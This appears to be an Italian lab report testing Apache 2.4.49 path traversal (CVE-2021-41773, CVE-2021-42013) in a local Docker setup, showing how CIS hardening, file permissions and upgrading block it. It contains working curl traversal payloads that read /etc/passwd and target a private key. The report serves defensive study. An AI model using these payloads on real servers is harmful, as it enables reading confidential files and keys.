# Analisi delle vulnerabilità

La versione di Apache HTTP Server scelta per l'ambiente, la 2.4.49, è stata selezionata perché affetta da vulnerabilità note e critiche, come documentato nella pagina ufficiale delle vulnerabilità di Apache HTTP Server 2.4 (https://httpd.apache.org/security/vulnerabilities_24.html#2.4.49).

## Descrizione della vulnerabilità (CVE-2021-41773)

Secondo la descrizione ufficiale del MITRE, CVE-2021-41773 è una vulnerabilità di Path Traversal causata da un errore nella normalizzazione dei percorsi introdotto nella versione 2.4.49. Un attaccante remoto può inviare richieste appositamente formattate per mappare URL a file al di fuori della Document Root. Se le directory esterne non sono protette dalla direttiva `Require all denied`, la lettura riesce. Se il modulo `mod_cgi` è abilitato, la vulnerabilità può portare a Remote Code Execution (RCE).

La falla è stata corretta in Apache 2.4.51, ma la 2.4.49 rimane vulnerabile. La CVE ha un punteggio CVSS 7.5 (High). Il punteggio è alto perché l'attacco è facilmente eseguibile da remoto, ma non compromette l'integrità o la disponibilità del server, bensì solo la riservatezza (permette di leggere file riservati).

### Mappatura nei cataloghi open

Per contestualizzare la vulnerabilità nei cataloghi richiesti dalla traccia, ho analizzato i seguenti record:

- **MITRE CVE**: il record ufficiale fornisce la descrizione tecnica e il punteggio di gravità. La pagina ufficiale di Apache conferma che la falla è stata risolta solo nella versione 2.4.51.
- **CWE**: la debolezza sottostante è la CWE-22 (Improper Limitation of a Pathname to a Restricted Directory). Questa categoria descrive i software che non neutralizzano correttamente elementi speciali come `../` nei percorsi, permettendo di uscire da una cartella limitata.
- **OWASP Top 10**: la CWE-22 rientra nella categoria A01:2021 – Broken Access Control. L'OWASP raccomanda di prevenire questa falla validando rigorosamente gli input e usando API che costruiscono i percorsi in modo sicuro.

### Un risultato inatteso: la configurazione CIS blocca già l'attacco "di base"

Il primo test di sfruttamento è stato eseguito con la configurazione hardenizzata del progetto ancora intatta, seguendo il payload classico documentato per questa CVE:

```powershell
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client\root_ca.crt --ssl-no-revoke
```

```bash
curl --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client/root_ca.crt
```

Il server ha risposto con `HTTP/1.1 403 Forbidden`. A prima vista il risultato sembrava spiegato dalla direttiva `Require all denied` sul blocco generale `<Directory />`, che nega l'accesso a tutto ciò che sta fuori dalla Document Root. Approfondendo, però, è emerso che in questo ambiente intervengono **due protezioni indipendenti**, e la prima da sola non basta a spiegare il risultato: è stata infatti la seconda, descritta di seguito, a bloccare davvero il test.

In `httpd.conf` è presente questa coppia di regole di hardening CIS, applicata globalmente e non solo dentro `htdocs` (CIS 5.13):

```properties
# CIS 5.13: nega tutti i file...
<FilesMatch "^.*$">
    Require all denied
</FilesMatch>
# ...e ammette solo le estensioni previste (e la richiesta di una cartella)
<FilesMatch "^(.*\.(css|html?|js|pdf|txt|xml|xsl|gif|ico|jpe?g|png))?$">
    Require method GET POST OPTIONS
</FilesMatch>
```

Questa regola nega l'accesso a qualunque file e lo riapre solo per un elenco di estensioni consentite (pagine, fogli di stile, script, immagini, ecc.) o per la richiesta di una cartella. Un file come `/etc/passwd`, privo di estensione, non rientra in nessuna delle eccezioni e resta quindi bloccato **anche quando** il blocco generale `<Directory />` viene reso permissivo, come dimostrato nel test seguente.

### Test 1 — hardening CIS 5.13 attivo, `<Directory />` reso vulnerabile

Per isolare l'effetto della sola direttiva sulla root, ho modificato temporaneamente `conf\httpd.conf`, impostando il blocco generale su `Require all granted` e lasciando invariata (attiva) la regola CIS 5.13:

```properties
<Directory />
    AllowOverride none
    Options None
    #Require all denied
    Require all granted
</Directory>
```

```powershell
docker compose restart apache
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client\root_ca.crt --ssl-no-revoke
```

```bash
docker compose restart apache
curl --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client/root_ca.crt
```

Il risultato è stato di nuovo `HTTP/1.1 403 Forbidden`, nonostante la direttiva sulla root fosse ormai permissiva. Questo conferma che, in questo ambiente, la regola CIS 5.13 agisce come una difesa in profondità indipendente dalla configurazione delle directory: un errore di configurazione sulla root, da solo, non basta a esporre un file senza estensione come `/etc/passwd`.

### Test 2 — hardening CIS 5.13 disattivato, dimostrazione della CVE "isolata"

Per dimostrare la vulnerabilità nel binario di Apache, indipendentemente dalle misure di hardening aggiuntive del progetto, ho disattivato temporaneamente anche la regola CIS 5.13, oltre a `<Directory />` (già reso permissivo nel passo precedente):

```properties
# CIS 5.13: nega tutti i file...
#<FilesMatch "^.*$">
#    Require all denied
#</FilesMatch>
```

```powershell
docker compose restart apache
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client\root_ca.crt --ssl-no-revoke
```

```bash
docker compose restart apache
curl --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client/root_ca.crt
```

Con entrambe le protezioni disattivate, il server ha restituito `HTTP/1.1 200 OK` con il contenuto completo del file `/etc/passwd`:

```
HTTP/1.1 200 OK
Content-Length: 971

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
apache:x:999:999::/var/www:/usr/sbin/nologin
```

Questo conferma che il server può essere costretto a leggere file arbitrari al di fuori della Document Root: la vulnerabilità è presente nel binario di Apache 2.4.49 e viene sfruttata con successo non appena vengono rimosse le protezioni di configurazione che la mitigano. Si nota inoltre, tra le righe restituite, l'utente di sistema dedicato `apache` (UID 999) creato dal Dockerfile per l'hardening CIS 3.1-3.3.

### Test 3 — tentativo di leggere la chiave privata del server

Sempre con entrambe le protezioni disattivate (configurazione massimamente vulnerabile), ho tentato di raggiungere la chiave privata del server, che nel container si trova in `/usr/local/apache2/private/server.key`:

```powershell
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/usr/local/apache2/private/server.key" --cacert client\root_ca.crt --ssl-no-revoke
```

```bash
curl --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/usr/local/apache2/private/server.key" --cacert client/root_ca.crt
```

Il server ha risposto con `HTTP/1.1 403 Forbidden`. Il fallimento non è dovuto ad Apache, che ha risolto correttamente il percorso (esattamente come nel caso di `/etc/passwd`), ma al sistema operativo: il processo Apache gira con l'utente dedicato `apache`, mentre la chiave privata, grazie all'hardening CIS 7.3, ha proprietario `root:root` e permessi 0400. Il sistema operativo ha negato la lettura, proteggendo la chiave da un'esfiltrazione anche nello scenario peggiore, in cui tutte le protezioni a livello di configurazione web sono state rimosse.

### Sintesi dei tre livelli di difesa osservati

I tre test mostrano tre barriere indipendenti, ciascuna sufficiente da sola a impedire uno scenario di attacco diverso:

| Protezione | Cosa blocca | Esito osservato |
|---|---|---|
| `Require all denied` su `<Directory />` | Qualsiasi file fuori dalla Document Root | Protezione di base, disattivata di proposito nei Test 1-3 per isolare le altre barriere |
| CIS 5.13 (`FilesMatch` su estensioni) | File senza estensione consentita (es. `/etc/passwd`) | 403 nel Test 1, anche con la root resa permissiva |
| Permessi di file system (0400, root:root) sulla chiave | Lettura della chiave privata da parte del processo Apache | 403 nel Test 3, anche con entrambe le protezioni precedenti disattivate |

Questo ambiente dimostra quindi il principio di difesa in profondità: la rimozione di una singola protezione (anche quella "canonica" per questa CVE) non è sufficiente a compromettere il sistema, perché altre misure di hardening, pensate per scopi diversi, intervengono comunque.

### Mitigazione

Al termine dei test ho ripristinato sia la regola CIS 5.13 sia la direttiva `<Directory /> Require all denied` in `conf\httpd.conf`, e ho riavviato il container con `docker compose restart apache`. Ho verificato il ripristino rileggendo la configurazione effettivamente caricata nel container e ripetendo il test, che è tornato a rispondere `403 Forbidden`.

La mitigazione definitiva per CVE-2021-41773 resta l'aggiornamento ad Apache HTTP Server 2.4.51 o successivo, perché la falla è nel codice di normalizzazione dei percorsi del binario e nessuna delle protezioni di configurazione qui descritte la corregge: la riducono a un rischio residuo, ma non la eliminano. In ambienti non aggiornabili immediatamente, le contromisure tampone includono: mantenere le regole `Require all denied` sulle directory di sistema, filtrare l'accesso per estensione come fa la regola CIS 5.13, applicare permessi restrittivi ai file sensibili e disabilitare il modulo `mod_cgi` se non è strettamente necessario (nell'ambiente risulta già disattivato, come verificato più sotto).

Come misura complementare, nell'ambiente è impostato anche `ServerTokens Prod` (CIS 8.1): l'header `Server` mostra solo `Apache`, senza numero di versione né sistema operativo, e un attaccante non legge direttamente che il server è la 2.4.49. Questo riduce l'esposizione ma non elimina la vulnerabilità, che resta nel binario e si sfrutta anche senza conoscere la versione.

## Nota sulla CVE-2021-41524 (HTTP/2)

Oltre alla vulnerabilità di Path Traversal, la versione Apache 2.4.49 è affetta anche da CVE-2021-41524. Questa falla riguarda un bug nel protocollo HTTP/2: un attaccante potrebbe inviare una richiesta malformata per causare un crash del server (Denial of Service).

Tuttavia, ho verificato che questa vulnerabilità non è applicabile al mio ambiente per due motivi:

1. **Configurazione**: ho controllato il file `conf\httpd.conf` con il comando:

   ```powershell
   Select-String -Path conf\httpd.conf -Pattern "LoadModule http2_module"
   ```

   ```bash
   grep -n "LoadModule http2_module" conf/httpd.conf
   ```

   Il risultato mostra che il modulo è commentato (`#LoadModule http2_module modules/mod_http2.so`), quindi HTTP/2 è disattivato a livello di server.

2. **Test pratico**: analizzando la connessione con `curl -v`, ho verificato che durante la negoziazione TLS il server accetta esclusivamente il protocollo HTTP/1.1:

   ```
   * ALPN: curl offers http/1.1
   * ALPN: server accepted http/1.1
   ```

Poiché la vulnerabilità risiede unicamente nel codice che gestisce le richieste HTTP/2, il fatto che il server utilizzi solo HTTP/1.1 lo rende immune a questo specifico attacco.

## Nota sulla CVE-2021-42013

La versione Apache 2.4.49 è legata anche a un'altra vulnerabilità critica: la CVE-2021-42013. Questa falla rappresenta un caso molto interessante dal punto di vista della sicurezza informatica, poiché è la diretta conseguenza di una patch incompleta.

### Descrizione della vulnerabilità

Quando il team di Apache ha rilasciato la versione 2.4.50, l'obiettivo era quello di correggere la falla di Path Traversal (CVE-2021-41773). Tuttavia, il filtro inserito per bloccare le sequenze di directory (`../`) si è rivelato insufficiente. La CVE-2021-42013 è una variante che sfrutta una doppia codifica dei caratteri (ad esempio `%%32%65` invece di `%2e`) per aggirare la correzione e ottenere lo stesso risultato: l'accesso a file al di fuori della Document Root.

### Impatto e gravità

A differenza della CVE precedente, questa vulnerabilità ha un punteggio CVSS di 9.8 (Critica). Il motivo dell'aumento di gravità è che, aggirando il filtro, l'attaccante ha nuovamente la possibilità non solo di leggere file sensibili, ma anche di raggiungere directory contenenti script eseguibili. Se il modulo CGI (`mod_cgi`) è attivo, questo permette l'esecuzione di codice da remoto (RCE) con i privilegi dell'utente web.

### Mitigazione

Poiché la 2.4.50 non è sicura, l'unica mitigazione definitiva per questa vulnerabilità (e per quella precedente) è l'aggiornamento alla versione Apache 2.4.51 o successiva. Valgono inoltre le stesse difese a più livelli descritte sopra per CVE-2021-41773 (regole su `<Directory>`, filtro per estensione CIS 5.13, permessi di file system), dato che anche questa variante punta a uscire dalla Document Root.

### Verifica con la configurazione attuale

Ho ripetuto l'attacco usato per CVE-2021-41773, sostituendo la codifica singola (`%2e`) con una doppia codifica (`%%32%65`), per verificare se il filtro CIS 5.13 e la direttiva `Require all denied` bloccano anche questa variante:

```powershell
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd" --cacert client\root_ca.crt --ssl-no-revoke
```

Il server ha risposto `HTTP/1.1 403 Forbidden`, con lo stesso esito ottenuto per la CVE-2021-41773. Questo conferma che le stesse difese, pensate per la 41773, bloccano anche questa variante basata sulla doppia codifica.

## CVE di versioni successive

Ho esaminato anche altre CVE di Apache successive alla 2.4.49. Alcune riguardano versioni che comprendono la 2.4.49 ma non sono sfruttabili nel mio ambiente perché i moduli coinvolti non sono caricati; un'altra riguarda solo versioni successive e non interessa la mia installazione. Ho verificato lo stato dei moduli con:

```powershell
Select-String -Path conf\httpd.conf -Pattern "LoadModule lua_module|LoadModule proxy_module|LoadModule cgi_module"
```

```bash
grep -nE "LoadModule (lua|proxy|cgi)_module" conf/httpd.conf
```

ottenendo:

```
conf\httpd.conf:130:#LoadModule lua_module modules/mod_lua.so
conf\httpd.conf:142:#LoadModule proxy_module modules/mod_proxy.so
conf\httpd.conf:187:    #LoadModule cgi_module modules/mod_cgi.so
```

Tutti e tre i moduli risultano commentati, quindi non caricati.

### CVE-2021-44790 (corretta in Apache 2.4.52)

La vulnerabilità colpisce le versioni fino alla 2.4.51, quindi include la 2.4.49. È un buffer overflow nel parser multipart del modulo `mod_lua` (usato per eseguire script Lua). Nel nostro ambiente `mod_lua` non è caricato: senza questo modulo attivo il codice vulnerabile non viene mai eseguito, quindi la CVE non è sfruttabile.

### CVE-2024-38472 (corretta in Apache 2.4.60)

È una vulnerabilità di tipo SSRF (Server-Side Request Forgery) che si manifesta principalmente su installazioni Windows (per il leak di hash NTLM) o in configurazioni che usano `mod_proxy` con determinate regole di rewrite. Il nostro ambiente gira su Linux (Docker) e il modulo `mod_proxy` non è caricato, quindi il vettore d'attacco non esiste.

### CVE-2026-119618 (corretta in Apache 2.4.71)

È una vulnerabilità di tipo race condition (esecuzione concorrente con sincronizzazione impropria) nella funzione `assign_headers()` di `mod_http2`, che può causare heap corruption e portare a Remote Code Execution. Secondo l'avviso ufficiale di Apache riguarda le versioni dalla 2.4.55 alla 2.4.70. La 2.4.49 è precedente a questo intervallo, quindi non è affetta. Inoltre, come verificato in precedenza, `mod_http2` è commentato e il server accetta solo HTTP/1.1.

# Test: mitigazione definitiva con l'aggiornamento di Apache

Gli altri test hanno mostrato che la configurazione riduce il rischio, ma non elimina la vulnerabilità, perché l'errore è nel codice di Apache 2.4.49. Per verificare che la correzione definitiva sia l'aggiornamento, ho ripetuto la prova con la versione 2.4.71, partendo dalla stessa configurazione vulnerabile del Test 2: Require all granted sulla radice <Directory /> e regola CIS 5.13 disattivata.

Per cambiare versione ho modificato la prima riga del Dockerfile in FROM httpd:2.4.71 e il nome dell'immagine in compose.yaml. Poi ho ricostruito il container con docker compose up -d --build. Con httpd -v ho controllato la versione e con httpd -t ho verificato che la configurazione fosse valida (Syntax OK). Infine ho lanciato lo stesso attacco usato in precedenza:

```powershell
curl.exe --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client/root_ca.crt --ssl-revoke-best-effort
```
```bash
curl --path-as-is -v "https://localhost:8443/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd" --cacert client/root_ca.crt --ssl-revoke-best-effort
```

Il confronto tra le due versioni, a parità di configurazione, è questo:

| Versione | Configurazione | Risposta |
|---|---|---|
| Apache 2.4.49 | vulnerabile (Test 2) | `200 OK`, contenuto di `/etc/passwd` |
| Apache 2.4.71 | vulnerabile (Test 2) | `400 Bad Request`, nessun contenuto |

Con la 2.4.71 il server rifiuta la richiesta come non valida e non restituisce nessun file. Quindi a bloccare l'attacco è il codice corretto di Apache e non le misure di configurazione. Questo conferma quello che dice la pagina ufficiale delle vulnerabilità di Apache: la falla è stata corretta nella 2.4.51, mentre la 2.4.50 era una correzione incompleta (CVE-2021-42013).

Conclusione: le misure di hardening (CIS 5.13, Require all denied, permessi sui file) riducono molto il rischio e formano una difesa in profondità, ma la mitigazione definitiva è aggiornare ad Apache 2.4.51 o successivo. In produzione l'aggiornamento va fatto come prima cosa. Le misure di configurazione servono come protezione in più o come soluzione temporanea quando non si può aggiornare subito.
